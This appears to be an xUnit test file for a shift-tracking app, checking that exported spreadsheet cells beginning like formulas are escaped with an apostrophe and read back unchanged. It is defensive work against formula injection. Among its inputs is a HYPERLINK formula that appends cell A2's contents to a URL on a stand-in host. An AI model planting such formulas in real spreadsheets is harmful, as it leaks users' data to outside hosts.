using Shifter.Application.Features.Import;
using Shifter.Application.Features.Papers;

using Xunit;

namespace Shifter.Tests;

/// <summary>
/// The archive's spreadsheet holds two columns of somebody's own words, the
/// name of the shift and the note. A spreadsheet works out any cell that opens
/// like a formula, so those two go out marked as text, and come back in as
/// they were written.
/// </summary>
public class SheetCellTests
{
    [Theory]
    [InlineData("=1+1", "'=1+1")]
    [InlineData("+380 44 000 00 00", "'+380 44 000 00 00")]
    [InlineData("-10% за бой посуды", "'-10% за бой посуды")]
    [InlineData("@olena закроет", "'@olena закроет")]
    [InlineData("\tс отступом", "'\tс отступом")]
    [InlineData("'=1+1", "''=1+1")]
    public void WordsThatOpenLikeAFormulaAreMarkedAsText(string written, string cell)
    {
        Assert.Equal(cell, TakeoutService.TextCell(written));
    }

    [Theory]
    [InlineData("")]
    [InlineData("обычный день")]
    [InlineData("Бар = хорошо")]
    [InlineData("2+2")]
    [InlineData("'уже с апострофом")]
    public void WordsThatDoNotAreLeftAsTheyAre(string written)
    {
        Assert.Equal(written, TakeoutService.TextCell(written));
    }

    [Fact]
    public void TheMarkGoesInsideTheQuotesWhenTheCellNeedsBoth()
    {
        // The separator forces the wrap and the quotes inside are doubled, as
        // for any other cell; the apostrophe is the first thing in the cell
        // and not in front of it.
        Assert.Equal(
            "\"'=HYPERLINK(\"\"http://example.test/?\"\"&A2;\"\"открыть\"\")\"",
            TakeoutService.TextCell("=HYPERLINK(\"http://example.test/?\"&A2;\"открыть\")"));
    }

    [Fact]
    public void ACarriageReturnAtTheFrontIsMarkedAndWrappedSoTheRowHolds()
    {
        // On its own it ends a row, in a spreadsheet and in our own reader.
        Assert.Equal("\"'\rвторая строка\"", TakeoutService.TextCell("\rвторая строка"));
        Assert.Equal("\"первая\rвторая\"", TakeoutService.TextCell("первая\rвторая"));
    }

    [Theory]
    [InlineData("=HYPERLINK(\"http://example.test/?\"&A2;\"открыть\")")]
    [InlineData("-10% за бой посуды")]
    [InlineData("+380 44 000 00 00")]
    [InlineData("@olena закроет")]
    [InlineData("\rвторая строка")]
    [InlineData("=СУММ(A1:A9)\nи вторая строка")]
    [InlineData("обычный день; с точкой с запятой")]
    [InlineData("'=1+1")]
    [InlineData("'-5 со своим апострофом")]
    public void ANoteCarriedOutAndReadBackInIsTheNoteThatWasWritten(string note)
    {
        // The archive's own row, read by the reader the import uses.
        var sheet = "Дата;Смена;Часы;Заработано;Чаевые;Заметка\r\n"
            + $"2026-11-04;{TakeoutService.TextCell("=Бар")};8;1600;-80.5;{TakeoutService.TextCell(note)}\r\n";

        var row = Csv.Parse(sheet)[1];

        Assert.Equal(6, row.Length);
        Assert.Equal("=Бар", Csv.Unguarded(row[1]));
        Assert.Equal(note, Csv.Unguarded(row[5]));

        // The figures beside them were never marked: a minus in front of a
        // number is the number.
        Assert.Equal("-80.5", row[4]);
    }

    [Theory]
    [InlineData("'=1+1", "=1+1")]
    [InlineData("'-5", "-5")]
    [InlineData("'обычная цитата'", "'обычная цитата'")]
    [InlineData("'", "'")]
    [InlineData("=1+1", "=1+1")]
    public void OnlyTheMarkAnExportPutThereComesOff(string cell, string read)
    {
        // An apostrophe that opens ordinary words is the person's own.
        Assert.Equal(read, Csv.Unguarded(cell));
    }
}
